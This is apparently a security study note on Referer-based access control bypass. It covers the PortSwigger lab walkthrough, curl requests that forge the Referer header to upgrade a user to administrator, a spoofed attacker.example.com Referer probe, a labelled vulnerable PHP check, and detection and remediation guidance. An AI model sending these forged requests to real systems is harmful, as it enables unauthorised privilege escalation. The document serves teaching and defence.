# Referer-based access control

The admin actions check that you arrived from the admin panel, by reading the `Referer` header. `Referer` is set by the client, so "arrived from the admin panel" means "claims to have arrived from the admin panel".

> [!warning] Authorised use only
> The forged request performs the administrative action directly — in the lab, a role upgrade. There is no read-only version of this test: proving the bypass means executing the privileged operation. Use a benign endpoint on a real target, and agree the acceptable evidence before you send anything.

---

## Overview

This lab completes the module's trio of *checks that exist but rest on the wrong input*. The panel itself is protected; its **actions** are not, and they compensate by asking where the request came from:

| Lab | Trusted input | Why it fails |
| --- | --- | --- |
| [[Method-based-access-control-can-be-circumvented]] | The HTTP verb | The client chooses the verb |
| [[URL-based-access-control-can-be-circumvented]] | A rewrite header | The client can send the header |
| **This lab** | **The `Referer` header** | **The client sets `Referer`** |

The reasoning behind the code is not absurd — it is a mis-application of a real pattern. `Referer` and `Origin` checking is legitimate **CSRF** defence, where the question is *did this request originate from my own page* and the threat is a cross-site forgery. Reused for **authorisation**, where the question is *is this principal permitted*, it answers nothing: the attacker is a legitimate authenticated user sending the request deliberately, so there is no cross-site origin to detect.

Classification: vertical privilege escalation, [CWE-807](https://cwe.mitre.org/data/definitions/807.html) *Reliance on Untrusted Inputs in a Security Decision*, [CWE-293](https://cwe.mitre.org/data/definitions/293.html) *Using Referer Field for Authentication*.

---

## How It Works

### The check and why it is empty

```php
// VULNERABLE — asks where you came from, not who you are.
if (str_contains($_SERVER['HTTP_REFERER'] ?? '', '/admin')) {
    upgrade_user($_GET['username']);
}
```

`Referer` is a request header. `curl -H`, Burp Repeater, `fetch()` with a custom header, and browser developer tools all set it freely. Nothing about it is verified, signed or bound to a session.

### Why the panel is protected and the actions are not

The developer applied a role check to `/admin`, saw that unprivileged users were refused, and reasoned that anyone reaching an admin *action* must therefore have passed through the panel. The `Referer` check encodes that reasoning. It confuses **the path a legitimate user takes** with **a constraint on all users** — the intended UI flow is a description of normal behaviour, never a boundary.

### `Referer` is unreliable even for honest users

Independently of the security failure, this design is functionally fragile, which is worth including in a report because it argues for removal on grounds a product owner will care about:

- **`Referrer-Policy`** may strip or truncate it. `no-referrer` removes it entirely; `strict-origin-when-cross-origin` — the modern browser default — sends only the origin cross-site, so the `/admin` path never survives.
- **HTTPS → HTTP navigation** drops it by default.
- **Privacy tooling, extensions and some corporate proxies** remove it.
- **`rel="noreferrer"`**, `<meta name="referrer">` and direct navigation all suppress it.

A control that legitimate users randomly fail, and attackers never fail, is inverted.

### The spelling

`Referer` is misspelled in the HTTP specification and has been since RFC 1945. The correct English spelling appears in the modern `Referrer-Policy` header. Both spellings occur, and code that checks for `Referrer` on the request will silently never match — which is its own class of bug.

---

## Finding It

**1. Find the actions, not just the panel.** Enumerate the endpoints the admin panel calls — role changes, deletions, exports. A protected index page with unprotected actions beneath it is the pattern.

**2. Baseline the denial with no `Referer`.**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$LOW" \
  'https://target.example.com/admin-roles?username=wiener&action=upgrade'
```

**3. Add the forged header and repeat.**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$LOW" \
  -H 'Referer: https://target.example.com/admin' \
  'https://target.example.com/admin-roles?username=wiener&action=upgrade'
```

A change in outcome between these two requests is the finding, and it is a two-request test.

**4. Probe how loose the comparison is.** Most implementations use substring matching, which is exploitable in its own right and worth noting separately:

```text
Referer: https://target.example.com/admin          exact
Referer: https://attacker.example.com/admin        substring match → passes
Referer: https://target.example.com/admin-fake     prefix match  → passes
Referer: https://target.example.com/x?q=/admin     appears in the query string → passes
```

If a header naming an external host passes, the check is trivially satisfiable from anywhere.

**5. Test `Origin` too.** The same reasoning is often applied to `Origin`, with the same result.

**6. Verify the side effect.** Re-read the account or request the privileged route to confirm the action executed rather than merely returning `200`.

---

## Exploitation

### Lab walkthrough — PortSwigger `referer-based-access-control`

**Credentials:** `wiener:peter` — **Goal:** promote yourself to administrator.

1. Log in as the administrator using the credentials the lab provides, open the admin panel, and upgrade a user while proxying. Capture the request:

   ```http
   GET /admin-roles?username=carlos&action=upgrade HTTP/2
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Referer: https://target-lab.web-security-academy.net/admin
   ```

2. Log in as `wiener` in a separate session. Confirm `/admin` is refused.
3. Send the captured request to Repeater. Replace the session cookie with `wiener`'s and change the username to `wiener`, keeping the `Referer` intact:

   ```http
   GET /admin-roles?username=wiener&action=upgrade HTTP/2
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Referer: https://target-lab.web-security-academy.net/admin
   ```

4. The request succeeds — the endpoint checked the header, not the role.
5. Remove the `Referer` header and resend to confirm it is the deciding factor: the request is now refused. This is the step that turns an observation into evidence.
6. Reload the account; `wiener` is now an administrator and the lab is solved.

Lab: <https://portswigger.net/web-security/access-control/lab-referer-based-access-control>

---

## Impact

- **Self-service vertical escalation** by any authenticated user, with no tooling beyond a proxy.
- **Persistent**, where the action writes a role — the attacker no longer needs the bypass afterwards.
- **All actions behind the panel**, not merely the one demonstrated, since the same check pattern is typically copied across them.
- **A control that fails open under privacy defaults.** As browsers strip `Referer` more aggressively, teams tend to *loosen* the check to fix breakage reports — making it weaker over time under pressure from legitimate users.

---

## Detection

The forged request is well-formed and authenticated. As with the other header-trust bypasses, the signal is a **contradiction between what the client asserts and what the server knows.**

- **`Referer` claiming a page the principal cannot access — the decisive rule.** A request carrying `Referer: .../admin` from a session whose role is `user` is contradictory: the server refused that page to that session, so the browser cannot legitimately have been on it. Log the header alongside the principal's role on privileged endpoints and alert on the mismatch.
- **Privileged action with no preceding request to the referring page.** Reconstruct the session's request sequence. A genuine administrator loads `/admin` and then acts; the forged request arrives with no such predecessor. Session-level sequence reconstruction catches this even when the header itself looks plausible.
- **`Referer` values inconsistent with the deployment.** External hosts, mismatched schemes, or paths that do not exist in the application — all indicate a hand-crafted header. Substring-matching implementations make these worth watching, because they are what a probing attacker sends.
- **Header present where browsers would strip it.** If your `Referrer-Policy` is `no-referrer` or `strict-origin`, a full path in `Referer` cannot have come from a compliant browser on your site. Policy and observation contradicting each other is high signal.
- **Role changes from non-administrative principals**, the authoritative confirmation shared with [[User-role-can-be-modified-in-user-profile]].

> [!note]
> **What normal traffic looks like.** Legitimate administrators produce `Referer: .../admin` constantly — the rule keys on the role mismatch, not the header, so genuine use is silent. Expect a long tail of *missing* `Referer` from privacy-conscious clients; absence is normal and is not an attack indicator.

---

## Remediation

### 1. Authorise on the principal's role, server-side

Replace the header check with a policy evaluation against session-derived identity. The question is "may this principal perform this action", and no request header participates in the answer.

### 2. Delete the `Referer` check entirely

Do not repair it. Tightening substring matching to exact matching preserves a control that is still fully client-controlled while making it look sturdier — which is worse, because it survives review.

### 3. Protect actions, not just pages

Every endpoint the panel calls carries its own policy check. Gating the index page and trusting navigation is the assumption that created this flaw.

### 4. Keep `Origin`/`Referer` checks for CSRF, where they belong

They are legitimate there, as one layer alongside anti-CSRF tokens and `SameSite` cookies. Be explicit in code and comments about which question a given check answers, because the confusion between the two is what produced this bug.

### 5. Make destructive actions non-idempotent and re-authenticated

Role changes and deletions should require a `POST`, a CSRF token, and step-up authentication. The lab's action being a `GET` is a second defect and makes the endpoint reachable by CSRF as well.

### 6. Test the forged header in CI

For each privileged endpoint, replay as a low-privileged user with a forged `Referer` and assert denial.

---

## References

- [PortSwigger Web Security Academy — Referer-based access control](https://portswigger.net/web-security/access-control/lab-referer-based-access-control)
- [OWASP WSTG — 4.5.3 Testing for Privilege Escalation (WSTG-ATHZ-03)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/03-Testing_for_Privilege_Escalation)
- [OWASP Cheat Sheet — Cross-Site Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [RFC 9110 §10.1.3 — the `Referer` header field](https://www.rfc-editor.org/rfc/rfc9110.html#name-referer)
- [MDN — `Referrer-Policy`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy)
- [CWE-293 — Using Referer Field for Authentication](https://cwe.mitre.org/data/definitions/293.html)
- [CWE-807 — Reliance on Untrusted Inputs in a Security Decision](https://cwe.mitre.org/data/definitions/807.html)

---

## Related

- [[Method-based-access-control-can-be-circumvented]] — the sibling: the check bound to an HTTP verb.
- [[URL-based-access-control-can-be-circumvented]] — the sibling: the check defeated by a rewrite header.
- [[User-role-controlled-by-request-parameter]] — a role asserted by the client rather than looked up.
- [[Unprotected-Admin-Functionality]] — the same admin surface with no check at all.
- [[Multi-step-process-with-no-access-control-on-one-step]] — the related assumption that the UI flow constrains the request order.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the parent model.
